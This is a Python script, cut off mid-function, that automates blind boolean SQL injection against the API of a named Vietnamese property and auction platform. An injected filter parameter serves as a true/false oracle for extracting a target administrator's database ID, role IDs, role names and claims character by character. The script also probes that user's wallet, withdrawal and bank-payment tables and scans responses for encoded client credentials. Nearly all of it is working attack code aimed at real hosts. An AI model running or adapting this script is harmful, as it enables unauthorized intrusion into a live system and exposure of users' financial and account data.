#!/usr/bin/env python3
# intent 20187 - 390730ee (admins[0]) real-user DB anchor closure (read-only)
import os, sys, json, time, hashlib, base64, subprocess, urllib.parse

INTENT = '20738'
HERE = os.path.dirname(os.path.abspath(__file__))


def _p(name, default):
    v = os.environ.get(name, default)
    if not os.path.isabs(v):
        v = os.path.join(HERE, v)
    return v


STATE_PATH = _p('PROBE_STATE', 'state_20277.json')
RESULT_PATH = _p('PROBE_RESULT', 'ops_adminsuser_anchor6_result.txt')
BUDGET = int(os.environ.get('PROBE_BUDGET', '60'))
MAXSEC = int(os.environ.get('PROBE_MAXSEC', '320'))
T0 = time.time()

UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
      '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
HJ = {'User-Agent': UA, 'Referer': 'https://app.noble.vn/', 'Origin': 'https://app.noble.vn/'}
RESOLVE = 'api-cms-ssg-portal.sunshinetech.com.vn:443:113.23.94.106'
API = 'https://api-noble-app.sunshinetech.com.vn'
IDP = 'https://idp.unicloudgroup.net/realms/realm_ssg_home/protocol/openid-connect/token'
PORTAL = 'https://api-cms-ssg-portal.sunshinetech.com.vn'
TARGET_SUB_S256 = '3753c75f'
TARGET_PREF_S256 = '62f7d435'

state = {}
probes = 0
SA = ''


def sha8(s):
    return hashlib.md5(str(s).encode('utf-8', 'ignore')).hexdigest()[:8]


def sha256_8(s):
    return hashlib.sha256(str(s).encode('utf-8', 'ignore')).hexdigest()[:8]


def log(msg):
    print('[%3ds] %s' % (int(time.time() - T0), msg), flush=True)


def save():
    try:
        with open(STATE_PATH, 'w') as f:
            json.dump(state, f, ensure_ascii=False, indent=1)
    except Exception as e:
        log('SAVE_ERR ' + repr(e))


def budget_ok():
    if probes >= BUDGET:
        return False
    if time.time() - T0 > MAXSEC - 8:
        return False
    if state.get('stoprun'):
        return False
    return True


def req(method, url, headers=None, data=None, resolve=None, maxsec=45):
    global probes
    probes += 1
    cmd = ['curl', '-sS', '--max-time', str(maxsec), '-X', method, '-o', '-', '-w', '\n__CODE__:%{http_code}']
    for k, v in (headers or {}).items():
        cmd += ['-H', '%s: %s' % (k, v)]
    if data is not None:
        cmd += ['--data-raw', data]
    if resolve:
        cmd += ['--resolve', resolve]
    cmd.append(url)
    p = subprocess.run(cmd, capture_output=True)
    out = p.stdout.decode('utf-8', 'ignore')
    if '\n__CODE__:' in out:
        body, code = out.rsplit('\n__CODE__:', 1)
        code = code.strip()
    else:
        body, code = out, ''
    ln = len(body.encode('utf-8', 'ignore'))
    md5 = hashlib.md5(body.encode('utf-8', 'ignore')).hexdigest()[:10]
    return code, ln, md5, body


def jload(s):
    try:
        return json.loads(s)
    except Exception:
        return None


def jwt_claims(tok):
    try:
        seg = tok.split('.')[1]
        seg += '=' * ((-len(seg)) % 4)
        return json.loads(base64.urlsafe_b64decode(seg).decode('utf-8', 'ignore'))
    except Exception:
        return {}


def find_creds(j):
    if not j:
        return None, None
    cands = []

    def walk(o):
        if isinstance(o, dict):
            for v in o.values():
                walk(v)
        elif isinstance(o, list):
            for v in o:
                walk(v)
        elif isinstance(o, str):
            cands.append(o)
    walk(j)
    for s in cands:
        toks = [s]
        if ' ' in s:
            toks.append(s.split(' ')[-1])
        for t in toks:
            t = t.strip().strip('"').strip("'")
            if len(t) < 8:
                continue
            try:
                pad = t + '=' * ((-len(t)) % 4)
                dec = base64.b64decode(pad).decode('utf-8', 'ignore')
            except Exception:
                continue
            if ':' in dec and not dec.lstrip().startswith('{'):
                a, b = dec.split(':', 1)
                if 3 <= len(a) <= 80 and 6 <= len(b) <= 200:
                    return a, b
            if dec.startswith('api_noble_app_backend') and len(dec) > 25:
                return 'api_noble_app_backend', dec[len('api_noble_app_backend'):]
            try:
                jj = json.loads(dec)
                if isinstance(jj, dict):
                    cid = jj.get('client_id') or jj.get('clientId') or jj.get('ClientId')
                    csec = jj.get('client_secret') or jj.get('clientSecret') or jj.get('ClientSecret')
                    if cid and csec:
                        return str(cid), str(csec)
            except Exception:
                pass
    return None, None


def summarize_rows(rows, maxn=4):
    out = []
    for r in rows[:maxn]:
        if isinstance(r, dict):
            d = {}
            for k, v in r.items():
                s = '' if v is None else str(v)
                d[str(k)] = 'str:%d:%s' % (len(s), sha8(s))
            out.append(d)
        else:
            out.append('scalar')
    return out


def rows_of(j):
    if isinstance(j, list):
        return [x for x in j if isinstance(x, dict)]
    if isinstance(j, dict):
        d = j.get('data')
        if isinstance(d, list):
            return [x for x in d if isinstance(x, dict)]
        if isinstance(d, dict):
            for k in ('items', 'list', 'rows', 'data', 'content'):
                if isinstance(d.get(k), list):
                    return [x for x in d[k] if isinstance(x, dict)]
        for k in ('result', 'Result', 'items', 'list', 'rows'):
            if isinstance(j.get(k), list):
                return [x for x in j[k] if isinstance(x, dict)]
    return []


def parse_banks(j):
    out = []
    for r in rows_of(j)[:6]:
        idg = str(r.get('id') or '')
        acno = str(r.get('acc_no') or '')
        rec = {'id_len': len(idg), 'id_sha8': sha8(idg),
               'acc_no_len': len(acno), 'acc_no_sha8': sha8(acno),
               'is_default': r.get('is_default'),
               'bank_code_len': len(str(r.get('bank_code') or '')),
               'acc_bank_sha8': sha8(str(r.get('acc_bank') or '')),
               'acc_branch_sha8': sha8(str(r.get('acc_branch') or '')),
               'acc_name_sha8': sha8(str(r.get('acc_name') or '')),
               'fields': sorted(str(k) for k in r.keys())}
        if len(idg) == 36:
            rec['id'] = idg
        if acno:
            rec['acc_no'] = acno
        out.append(rec)
    return out


def oracle(label, pred):
    db = state.setdefault('db', {})
    if label in db and db[label].get('verdict') in ('T', 'F'):
        return db[label]['verdict']
    if state.get('stoprun'):
        return 'SKIP'
    if len(pred) > 180:
        log('DB OVERLEN %s plen=%d' % (label, len(pred)))
        db[label] = {'verdict': 'SKIP_LEN', 'plen': len(pred)}
        save()
        return 'SKIP'
    if not budget_ok():
        return None
    time.sleep(2.0)
    flt = "abc' OR (" + pred + ") OR ''='"
    url = (PORTAL + '/api/v1/dictionary/GetDicPage?tableName=Companies&filter='
           + urllib.parse.quote(flt, safe='') + '&offSet=0&pageSize=5')
    h = dict(HJ)
    h['Authorization'] = 'Bearer ' + SA
    code, ln, md5, body = req('GET', url, h, resolve=RESOLVE, maxsec=40)
    rt = None
    try:
        jj = jload(body)
        if isinstance(jj, dict):
            rt = jj.get('recordsTotal')
            if rt is None and isinstance(jj.get('data'), dict):
                rt = jj['data'].get('recordsTotal')
    except Exception:
        pass
    if code == '200':
        if md5[:10] == 'd6fd2e69b3' or rt == 18:
            v = 'T'
        elif md5[:10] == '8aa7610281' or rt == 0:
            v = 'F'
        else:
            v = 'OTHER'
    else:
        v = 'ERR'
    db[label] = {'verdict': v, 'http': code, 'len': ln, 'md5': md5, 'rt': rt, 'plen': len(pred)}
    log('DB %s v=%s http=%s len=%d md5=%s rt=%s plen=%d' % (label, v, code, ln, md5, rt, len(pred)))
    if v == 'ERR':
        errs = state.setdefault('err500', [])
        if label not in errs:
            errs.append(label)
        if len(set(errs)) >= 3:
            state['stoprun'] = True
            log('STOPRUN err>=3')
    save()
    return v


def anchor(key, pred):
    an = state.setdefault('anchors', {})
    if an.get(key) in ('T', 'F'):
        return an[key]
    if not budget_ok():
        return None
    v = oracle(key, pred)
    if v in ('T', 'F'):
        an[key] = v
        save()
    return v



# ================= intent 20277 additions =================
HEX16 = '0123456789abcdef'
DASH_POS = (9, 14, 19, 24)
UM = '[dbUserManager].dbo.[AspNetUsers]'


def _um_str(u, pos):
    return ("(SELECT SUBSTRING(MIN(CAST(Id AS nvarchar(36))),%d,1) FROM %s "
            "WHERE UserName=N'%s')" % (pos, UM, u))


def _um_char(u, pos, midc):
    return ("(SELECT ASCII(SUBSTRING(MIN(CAST(Id AS nvarchar(36))),%d,1)) FROM %s "
            "WHERE UserName=N'%s')<=%d" % (pos, UM, u, midc))


def dbid_phase():
    u = str(state.get('uname') or '')
    d = state.setdefault('dbid', {})
    if not u or d.get('done'):
        return
    if not d.get('gate'):
        if not budget_ok():
            return
        v = oracle('um2_gate', "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s')>0" % (UM, u))
        if v == 'T':
            d['gate'] = 'T'; save()
        elif v == 'F':
            d['gate'] = 'F'; d['done'] = True; d['verified'] = False; save(); return
        else:
            save(); return
    if 'len' not in d:
        if not budget_ok():
            return
        v = oracle('um2_len36',
                   "(SELECT LEN(MIN(CAST(Id AS nvarchar(36)))) FROM %s WHERE UserName=N'%s')=36" % (UM, u))
        if v == 'T':
            d['len'] = 36; save()
        elif v == 'F':
            d['len_lo'] = 1; d['len_hi'] = 64; save()
        else:
            save(); return
    if not d.get('len'):
        while budget_ok() and d['len_lo'] < d['len_hi']:
            mid = (d['len_lo'] + d['len_hi']) // 2
            v = oracle('um2_lenle_%d' % mid,
                       "(SELECT LEN(MIN(CAST(Id AS nvarchar(36)))) FROM %s WHERE UserName=N'%s')<=%d" % (UM, u, mid))
            if v == 'T':
                d['len_hi'] = mid
            elif v == 'F':
                d['len_lo'] = mid + 1
            else:
                save(); return
            save()
        if d['len_lo'] >= d['len_hi']:
            d['len'] = d['len_lo']; save()
        else:
            return
    if d['len'] != 36:
        d['len_mismatch'] = True; d['done'] = True; d['verified'] = False; save(); return

    while budget_ok() and int(d.get('pos') or 1) <= 36:
        pos = int(d.get('pos') or 1)
        if pos in DASH_POS and ('dash_%d' % pos) not in d:
            v = oracle('um2_dash_%d' % pos, _um_str(u, pos) + "=N'-'")
            if v == 'T':
                d['dash_%d' % pos] = True
                d['chars'] = d.get('chars', '') + '-'
                d['pos'] = pos + 1
                save(); continue
            elif v == 'F':
                d['dash_%d' % pos] = False; save()
            else:
                save(); return
        if pos == 15 and not d.get('p15_tried'):
            v = oracle('um2_p15_is4', _um_str(u, 15) + "=N'4'")
            if v == 'T':
                d['p15_tried'] = True
                d['chars'] = d.get('chars', '') + '4'
                d['pos'] = 16
                save(); continue
            elif v == 'F':
                d['p15_tried'] = True; save()
            else:
                save(); return
        if pos == 20 and not d.get('p20_tried'):
            v = oracle('um2_p20_invar', _um_str(u, 20) + " IN (N'8',N'9',N'a',N'b')")
            if v == 'T':
                d['p20_tried'] = True; d['lo'] = 8; d['hi'] = 11
            elif v == 'F':
                d['p20_tried'] = True
            else:
                save(); return
            save()
        if 'lo' not in d:
            d['lo'] = 0; d['hi'] = 15
        while budget_ok() and d['lo'] < d['hi']:
            mid = (d['lo'] + d['hi']) // 2
            v = oracle('um2_c_%d_%d' % (pos, mid), _um_char(u, pos, ord(HEX16[mid])))
            if v == 'T':
                d['hi'] = mid
            elif v == 'F':
                d['lo'] = mid + 1
            else:
                save(); return
            save()
        if d['lo'] < d['hi']:
            return
        d['chars'] = d.get('chars', '') + HEX16[d['lo']]
        d['pos'] = pos + 1
        d.pop('lo', None); d.pop('hi', None)
        save()

    if int(d.get('pos') or 1) > 36 and not d.get('verified'):
        ch = d.get('chars', '')
        if len(ch) == 36:
            v = oracle('um2_verify',
                       "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s' AND CAST(Id AS nvarchar(36))=N'%s')>0" % (UM, u, ch))
            if v == 'T':
                d['verified'] = True; d['done'] = True; save()
            elif v == 'F':
                d['verified'] = False; d['done'] = True; d['verify_f'] = True; save()
            else:
                return


def dbid_anchor_phase():
    d = state.get('dbid') or {}
    if not (d.get('done') and d.get('verified')):
        return
    dbidv = d.get('chars') or ''
    if len(dbidv) != 36:
        return
    a = state.setdefault('dba', {})
    jobs = [
        ('dba_lw', "(SELECT COUNT(*) FROM dbNobleHome..lots_auction_withdraw WHERE CAST(userid AS nvarchar(36))=N'%s')>0" % dbidv),
        ('dba_osc', "(SELECT COUNT(*) FROM dbNobleHome..order_sales_commission_trans WHERE CAST(userId AS nvarchar(36))=N'%s')>0" % dbidv),
        ('dba_uw', "(SELECT COUNT(*) FROM dbNobleHome..UserWallet WHERE CAST(userId AS nvarchar(36))=N'%s')>0" % dbidv),
        ('dba_mb', "(SELECT COUNT(*) FROM dbNobleHome..account_mb WHERE CAST(custid AS nvarchar(36))=N'%s')>0" % dbidv),
    ]
    for key, pred in jobs:
        if a.get(key) in ('T', 'F'):
            continue
        if not budget_ok():
            save(); return
        v = oracle(key, pred)
        if v in ('T', 'F'):
            a[key] = v; save()
        else:
            save(); return
    if a.get('dba_lw') == 'T':
        for key, suffix in (('dba_lw_amt', ' AND withdraw_amt>0'),
                            ('dba_lw_status_gt0', ' AND status>0')):
            if a.get(key) not in ('T', 'F'):
                if not budget_ok():
                    save(); return
                v = oracle(key, "(SELECT COUNT(*) FROM dbNobleHome..lots_auction_withdraw WHERE CAST(userid AS nvarchar(36))=N'%s'%s)>0" % (dbidv, suffix))
                if v in ('T', 'F'):
                    a[key] = v; save()
                else:
                    save(); return
    if a.get('dba_uw') == 'T' and a.get('dba_uw_amt') not in ('T', 'F'):
        if not budget_ok():
            save(); return
        v = oracle('dba_uw_amt', "(SELECT COUNT(*) FROM dbNobleHome..UserWallet WHERE CAST(userId AS nvarchar(36))=N'%s' AND walletAmt>0)>0" % dbidv)
        if v in ('T', 'F'):
            a['dba_uw_amt'] = v; save()
        else:
            save(); return



def rid2_name_phase():
    r = state.get('dbr') or {}
    d = state.get('dbid') or {}
    if not (d.get('done') and d.get('verified')):
        return
    dbidv = d.get('chars') or ''
    if len(dbidv) != 36:
        return
    if r.get('dbr_multi') != 'T':
        return
    ns = state.setdefault('rn2', {})
    if ns.get('done'):
        return
    IN = "SELECT RoleId FROM dbUserManager..AspNetUserRoles WHERE UserId='%s'" % dbidv
    def sq(agg):
        return "(SELECT %s(name) FROM dbUserManager..AspNetRoles WHERE Id IN(%s))" % (agg, IN)
    if not ns.get('src'):
        if not budget_ok():
            save(); return
        v = oracle('rn2_min_lt', sq('MIN') + "<N'rol_hrm_all'")
        if v == 'T':
            ns['src'] = 'MIN'; save()
        elif v == 'F':
            if not budget_ok():
                save(); return
            v2 = oracle('rn2_max_gt', sq('MAX') + ">N'rol_hrm_all'")
            if v2 == 'T':
                ns['src'] = 'MAX'; save()
            elif v2 == 'F':
                ns['src'] = 'MAX'; ns['src_flag'] = 'max_le_hrm'; save()
            else:
                save(); return
        else:
            save(); return
    src = ns['src']
    def sqs():
        return "(SELECT %s(name) FROM dbUserManager..AspNetRoles WHERE Id IN(%s))" % (src, IN)
    if not ns.get('len'):
        lo, hi = 1, 40
        while lo < hi:
            if not budget_ok():
                save(); return
            mid = (lo + hi) // 2
            pred = "(SELECT LEN(%s(name)) FROM dbUserManager..AspNetRoles WHERE Id IN(%s))>%d" % (src, IN, mid)
            v = oracle('rn2_L_%s_%d' % (src, mid), pred)
            if v == 'T':
                lo = mid + 1
            elif v == 'F':
                hi = mid
            else:
                save(); return
        ns['len'] = lo; save()
    L = int(ns['len'])
    pre = ns.get('pre') or ''
    CH = '_0123456789abcdefghijklmnopqrstuvwxyz'
    while len(pre) < L and len(pre) < 11:
        if not budget_ok():
            save(); return
        lo, hi = 0, len(CH)
        while lo < hi:
            if not budget_ok():
                save(); return
            mid = (lo + hi) // 2
            cand = pre + CH[mid]
            v = oracle('rn2_C_%s_%d_%s' % (src, len(cand), sha8(cand)), sqs() + "<N'%s'" % cand)
            if v == 'T':
                hi = mid
            elif v == 'F':
                lo = mid + 1
            else:
                save(); return
        idx = lo - 1
        if idx < 0:
            ns['unknown_char_at'] = len(pre) + 1; ns['done'] = True; save(); return
        pre = pre + CH[idx]
        ns['pre'] = pre; save()
    if len(pre) >= L:
        ns['done'] = True; ns['name_sha8'] = sha8(pre); ns['name_len'] = len(pre)
    elif len(pre) >= 11:
        ns['trunc'] = True; ns['name_sha8'] = sha8(pre); ns['name_len'] = len(pre)
    save()

def dbid_role_phase():
    d = state.get('dbid') or {}
    if not (d.get('done') and d.get('verified')):
        return
    dbidv = d.get('chars') or ''
    r = state.setdefault('dbr', {})
    if not r.get('gate'):
        if not budget_ok():
            return
        v = oracle('dbr_gate', "(SELECT COUNT(*) FROM dbUserManager..AspNetUserRoles WHERE CAST(UserId AS nvarchar(36))=N'%s')>0" % dbidv)
        if v in ('T', 'F'):
            r['gate'] = v; save()
            if v == 'F':
                return
        else:
            save(); return
    if r.get('gate') != 'T':
        return
    W = "WHERE UserId=N'%s'" % dbidv
    if not r.get('rid_done'):
        if not r.get('rid_len'):
            if not budget_ok():
                return
            v = oracle('dbr_rid_len36',
                       "(SELECT LEN(MIN(CAST(RoleId AS nvarchar(36)))) FROM dbUserManager..AspNetUserRoles %s)=36" % W)
            if v == 'T':
                r['rid_len'] = 36; save()
            elif v == 'F':
                r['rid_len_lo'] = 1; r['rid_len_hi'] = 64; save()
            else:
                save(); return
        if not r.get('rid_len'):
            while budget_ok() and r['rid_len_lo'] < r['rid_len_hi']:
                mid = (r['rid_len_lo'] + r['rid_len_hi']) // 2
                v = oracle('dbr_rid_lenle_%d' % mid,
                           "(SELECT LEN(MIN(CAST(RoleId AS nvarchar(36)))) FROM dbUserManager..AspNetUserRoles %s)<=%d" % (W, mid))
                if v == 'T':
                    r['rid_len_hi'] = mid
                elif v == 'F':
                    r['rid_len_lo'] = mid + 1
                else:
                    save(); return
                save()
            if r['rid_len_lo'] >= r['rid_len_hi']:
                r['rid_len'] = r['rid_len_lo']; save()
            else:
                return
        if r.get('rid_len') != 36:
            r['rid_done'] = True; r['rid_badlen'] = True; save(); return
        while budget_ok() and int(r.get('rid_pos') or 1) <= 36:
            pos = int(r.get('rid_pos') or 1)
            if pos in DASH_POS and ('rid_dash_%d' % pos) not in r:
                v = oracle('dbr_rid_dash_%d' % pos,
                           "(SELECT SUBSTRING(MIN(CAST(RoleId AS nvarchar(36))),%d,1) FROM dbUserManager..AspNetUserRoles %s)=N'-'" % (pos, W))
                if v == 'T':
                    r['rid_dash_%d' % pos] = True
                    r['rid_chars'] = r.get('rid_chars', '') + '-'
                    r['rid_pos'] = pos + 1
                    save(); continue
                elif v == 'F':
                    r['rid_dash_%d' % pos] = False; save()
                else:
                    save(); return
            if 'rlo' not in r:
                r['rlo'] = 0; r['rhi'] = 15
            while budget_ok() and r['rlo'] < r['rhi']:
                mid = (r['rlo'] + r['rhi']) // 2
                v = oracle('dbr_rid_c_%d_%d' % (pos, mid),
                           "(SELECT ASCII(SUBSTRING(MIN(CAST(RoleId AS nvarchar(36))),%d,1)) FROM dbUserManager..AspNetUserRoles %s)<=%d" % (pos, W, ord(HEX16[mid])))
                if v == 'T':
                    r['rhi'] = mid
                elif v == 'F':
                    r['rlo'] = mid + 1
                else:
                    save(); return
                save()
            if r['rlo'] < r['rhi']:
                return
            r['rid_chars'] = r.get('rid_chars', '') + HEX16[r['rlo']]
            r['rid_pos'] = pos + 1
            r.pop('rlo', None); r.pop('rhi', None)
            save()
        if int(r.get('rid_pos') or 1) > 36 and not r.get('rid_verified'):
            rid = r.get('rid_chars', '')
            if len(rid) == 36:
                v = oracle('dbr_rid_verify',
                           "(SELECT COUNT(*) FROM dbUserManager..AspNetUserRoles WHERE UserId=N'%s' AND RoleId=N'%s')>0" % (dbidv, rid))
                if v == 'T':
                    r['rid_verified'] = True; r['rid_done'] = True; save()
                elif v == 'F':
                    r['rid_verified'] = False; r['rid_done'] = True; r['rid_verify_f'] = True; save()
                else:
                    return
    rid = r.get('rid_chars') or ''
    if r.get('rid_verified') and len(rid) == 36:
        role_phase2(r, rid, dbidv)


CH_ROLE = '_abcdefghijklmnopqrstuvwxyz'
ROLE_CAND = ('rol_admin', 'rol_inv_admin', 'rol_super_admin', 'rol_agency_admin', 'rol_agency',
             'rol_saler_admin', 'rol_saler', 'rol_manager', 'rol_operator', 'administrator', 'admin')


def role_phase2(r, rid, dbidv):
    # 1) AspNetRoles row existence
    if r.get('rn_exist') not in ('T', 'F'):
        if not budget_ok():
            save(); return
        v = oracle('rn_exist', "(SELECT COUNT(*) FROM dbUserManager..AspNetRoles WHERE CAST(Id AS nvarchar(36))=N'%s')>0" % rid)
        if v in ('T', 'F'):
            r['rn_exist'] = v; save()
        else:
            save(); return
        if v == 'F':
            return
    if r.get('rn_exist') != 'T':
        return
    # 2) multi-role check
    if r.get('dbr_multi') not in ('T', 'F'):
        if not budget_ok():
            save(); return
        v = oracle('dbr_multi', "(SELECT COUNT(*) FROM dbUserManager..AspNetUserRoles WHERE CAST(UserId AS nvarchar(36))=N'%s')>1" % dbidv)
        if v in ('T', 'F'):
            r['dbr_multi'] = v; save()
        else:
            save(); return
    # 3) candidate role names
    for cand in ROLE_CAND:
        key = 'rn_%s' % cand
        if r.get(key) in ('T', 'F'):
            continue
        if not budget_ok():
            save(); return
        v = oracle(key, "(SELECT COUNT(*) FROM dbUserManager..AspNetRoles WHERE CAST(Id AS nvarchar(36))=N'%s' AND name=N'%s')>0" % (rid, cand))
        if v in ('T', 'F'):
            r[key] = v; save()
            if v == 'T':
                r['rn_hit'] = cand
                break
        else:
            save(); return
    if not r.get('rn_hit'):
        # 4) role name length (scalar, non-aggregate)
        if not r.get('rn_len'):
            if r.get('rn_len_lo') is None:
                r['rn_len_lo'] = 1; r['rn_len_hi'] = 64; save()
            while budget_ok() and r['rn_len_lo'] < r['rn_len_hi']:
                mid = (r['rn_len_lo'] + r['rn_len_hi']) // 2
                v = oracle('rn_len_le_%d' % mid,
                           "(SELECT LEN(name) FROM dbUserManager..AspNetRoles WHERE CAST(Id AS nvarchar(36))=N'%s')<=%d" % (rid, mid))
                if v == 'T':
                    r['rn_len_hi'] = mid
                elif v == 'F':
                    r['rn_len_lo'] = mid + 1
                else:
                    save(); return
                save()
            if r['rn_len_lo'] >= r['rn_len_hi']:
                r['rn_len'] = r['rn_len_lo']; save()
            else:
                return
        # 5) common prefix probe 'rol_'
        if 'rn_pref_rol' not in r and int(r.get('rn_len') or 0) >= 4:
            if not budget_ok():
                save(); return
            v = oracle('rn_pref_rol', "(SELECT COUNT(*) FROM dbUserManager..AspNetRoles WHERE CAST(Id AS nvarchar(36))=N'%s' AND SUBSTRING(name,1,4)=N'rol_')>0" % rid)
            if v in ('T', 'F'):
                r['rn_pref_rol'] = v; save()
                if v == 'T' and not r.get('rn_pos'):
                    r['rn_pos'] = 5
            else:
                save(); return
        if not r.get('rn_pos'):
            r['rn_pos'] = 1
        while budget_ok() and int(r['rn_pos']) <= int(r.get('rn_len') or 0):
            pos = int(r['rn_pos'])
            if 'rn_lo' not in r:
                r['rn_lo'] = 0; r['rn_hi'] = len(CH_ROLE) - 1
            while budget_ok() and r['rn_lo'] < r['rn_hi']:
                mid = (r['rn_lo'] + r['rn_hi']) // 2
                v = oracle('rn_c_%d_%d' % (pos, mid),
                           "(SELECT ASCII(SUBSTRING(name,%d,1)) FROM dbUserManager..AspNetRoles WHERE CAST(Id AS nvarchar(36))=N'%s')<=%d" % (pos, rid, ord(CH_ROLE[mid])))
                if v == 'T':
                    r['rn_hi'] = mid
                elif v == 'F':
                    r['rn_lo'] = mid + 1
                else:
                    save(); return
                save()
            if r['rn_lo'] < r['rn_hi']:
                return
            r['rn_chars'] = r.get('rn_chars', '') + CH_ROLE[r['rn_lo']]
            r['rn_pos'] = pos + 1
            r.pop('rn_lo', None); r.pop('rn_hi', None)
            save()
        if int(r.get('rn_pos') or 1) > int(r.get('rn_len') or 0) and not r.get('rn_verified'):
            nm = r.get('rn_chars', '')
            if r.get('rn_pref_rol') == 'T':
                nm = 'rol_' + nm
            if len(nm) == int(r.get('rn_len') or 0):
                v = oracle('rn_verify', "(SELECT COUNT(*) FROM dbUserManager..AspNetRoles WHERE CAST(Id AS nvarchar(36))=N'%s' AND name=N'%s')>0" % (rid, nm))
                if v in ('T', 'F'):
                    r['rn_verified'] = (v == 'T'); r['rn_name'] = nm; save()
                else:
                    return
    # 6) role claims
    if r.get('rc_cnt') not in ('T', 'F'):
        if not budget_ok():
            save(); return
        v = oracle('rc_cnt', "(SELECT COUNT(*) FROM dbUserManager..AspNetRoleClaims WHERE CAST(RoleId AS nvarchar(36))=N'%s')>0" % rid)
        if v in ('T', 'F'):
            r['rc_cnt'] = v; save()
        else:
            save(); return
    if r.get('rc_cnt') == 'T' and r.get('rc_chat_admin') not in ('T', 'F'):
        if not budget_ok():
            save(); return
        v = oracle('rc_chat_admin', "(SELECT COUNT(*) FROM dbUserManager..AspNetRoleClaims WHERE CAST(RoleId AS nvarchar(36))=N'%s' AND ClaimValue=N'chat_admin')>0" % rid)
        if v in ('T', 'F'):
            r['rc_chat_admin'] = v; save()
        else:
            save(); return
    # 7) second role if multi
    if r.get('dbr_multi') == 'T':
        if r.get('rid2_gt') not in ('T', 'F'):
            if not budget_ok():
                save(); return
            v = oracle('rid2_gt', "(SELECT COUNT(*) FROM dbUserManager..AspNetUserRoles WHERE UserId=N'%s' AND RoleId>N'%s')>0" % (dbidv, rid))
            if v in ('T', 'F'):
                r['rid2_gt'] = v; save()
            else:
                save(); return
        if r.get('rid2_gt') == 'T' and not r.get('rid2_verified'):
            while budget_ok() and int(r.get('rid2_pos') or 1) <= 36:
                pos = int(r.get('rid2_pos') or 1)
                if pos in DASH_POS and ('rid2_dash_%d' % pos) not in r:
                    v = oracle('rid2_dash_%d' % pos,
                               "(SELECT SUBSTRING(MIN(RoleId),%d,1) FROM dbUserManager..AspNetUserRoles WHERE RoleId>N'%s')=N'-'" % (pos, rid))
                    if v == 'T':
                        r['rid2_dash_%d' % pos] = True
                        r['rid2_chars'] = r.get('rid2_chars', '') + '-'
                        r['rid2_pos'] = pos + 1; save(); continue
                    elif v == 'F':
                        r['rid2_dash_%d' % pos] = False; save()
                    else:
                        save(); return
                if 'rid2_lo' not in r:
                    r['rid2_lo'] = 0; r['rid2_hi'] = 15
                while budget_ok() and r['rid2_lo'] < r['rid2_hi']:
                    mid = (r['rid2_lo'] + r['rid2_hi']) // 2
                    v = oracle('rid2_c_%d_%d' % (pos, mid),
                               "(SELECT ASCII(SUBSTRING(MIN(RoleId),%d,1)) FROM dbUserManager..AspNetUserRoles WHERE RoleId>N'%s')<=%d" % (pos, rid, ord(HEX16[mid])))
                    if v == 'T':
                        r['rid2_hi'] = mid
                    elif v == 'F':
                        r['rid2_lo'] = mid + 1
                    else:
                        save(); return
                    save()
                if r['rid2_lo'] < r['rid2_hi']:
                    return
                r['rid2_chars'] = r.get('rid2_chars', '') + HEX16[r['rid2_lo']]
                r['rid2_pos'] = pos + 1
                r.pop('rid2_lo', None); r.pop('rid2_hi', None)
                save()
            rid2 = r.get('rid2_chars') or ''
            if len(rid2) == 36 and not r.get('rid2_verified'):
                v = oracle('rid2_verify', "(SELECT COUNT(*) FROM dbUserManager..AspNetUserRoles WHERE UserId=N'%s' AND RoleId=N'%s')>0" % (dbidv, rid2))
                if v in ('T', 'F'):
                    r['rid2_verified'] = (v == 'T'); save()
                else:
                    return


def app_profile_phase():
    b = (state.get('banks') or [])
    bid0 = str(b[0].get('id') or '') if (b and isinstance(b[0], dict)) else ''
    if len(bid0) != 36:
        return
    p = state.setdefault('appf', {})
    jobs = [
        ('appf_cnt_gt1', "(SELECT COUNT(*) FROM dbNobleHome..auction_payment WHERE CAST(accOid AS nvarchar(36))=N'%s')>1" % bid0),
        ('appf_col_oid', "(SELECT COUNT(*) FROM dbNobleHome.sys.columns WHERE object_id=OBJECT_ID(N'dbNobleHome.dbo.auction_payment') AND name=N'oid')>0"),
        ('appf_col_accOid', "(SELECT COUNT(*) FROM dbNobleHome.sys.columns WHERE object_id=OBJECT_ID(N'dbNobleHome.dbo.auction_payment') AND name=N'accOid')>0"),
    ]
    for key, pred in jobs:
        if p.get(key) in ('T', 'F'):
            continue
        if not budget_ok():
            save(); return
        v = oracle(key, pred)
        if v in ('T', 'F'):
            p[key] = v; save()
        else:
            save(); return
    if p.get('appf_col_oid') == 'T' and p.get('appf_oid_nn') not in ('T', 'F'):
        if not budget_ok():
            save(); return
        v = oracle('appf_oid_nn', "(SELECT COUNT(*) FROM dbNobleHome..auction_payment WHERE CAST(accOid AS nvarchar(36))=N'%s' AND oid IS NOT NULL)>0" % bid0)
        if v in ('T', 'F'):
            p['appf_oid_nn'] = v; save()
        else:
            save(); return


def finish2():
    d = state.get('dbid') or {}
    a = state.get('dba') or {}
    r = state.get('dbr') or {}
    p = state.get('appf') or {}
    ch = d.get('chars') or ''
    ridc = r.get('rid_chars') or ''
    summary = {
        'run_seq': state.get('run_seq'),
        'probes': probes,
        'elapsed': int(time.time() - T0),
        'stoprun': bool(state.get('stoprun')),
        'err500': list(state.get('err500') or []),
        'dbid': {'gate': d.get('gate'), 'len': d.get('len'), 'pos': d.get('pos'),
                 'done': d.get('done'), 'verified': d.get('verified'),
                 'chars_len': len(ch), 'chars_sha8': sha8(ch),
                 'chars_prefix': ch[:8], 'verify_f': d.get('verify_f')},
        'dba': a,
        'dbr': {'gate': r.get('gate'), 'rid_pos': r.get('rid_pos'), 'rid_len': r.get('rid_len'),
                'rid_done': r.get('rid_done'), 'rid_verified': r.get('rid_verified'),
                'rid_chars_len': len(ridc), 'rid_chars_sha8': sha8(ridc),
                'rn_exist': r.get('rn_exist'), 'dbr_multi': r.get('dbr_multi'),
                'rn_len': r.get('rn_len'), 'rn_pref_rol': r.get('rn_pref_rol'),
                'rn_pos': r.get('rn_pos'), 'rn_chars_len': len(r.get('rn_chars') or ''),
                'rn_verified': r.get('rn_verified'), 'rn_name': r.get('rn_name'), 'rn_hit': r.get('rn_hit'),
                'rc_cnt': r.get('rc_cnt'), 'rc_chat_admin': r.get('rc_chat_admin'),
                'rid2_gt': r.get('rid2_gt'), 'rid2_pos': r.get('rid2_pos'),
                'rid2_verified': r.get('rid2_verified'),
                'rid2_chars_len': len(r.get('rid2_chars') or ''), 'rid2_sha8': sha8(r.get('rid2_chars') or ''),
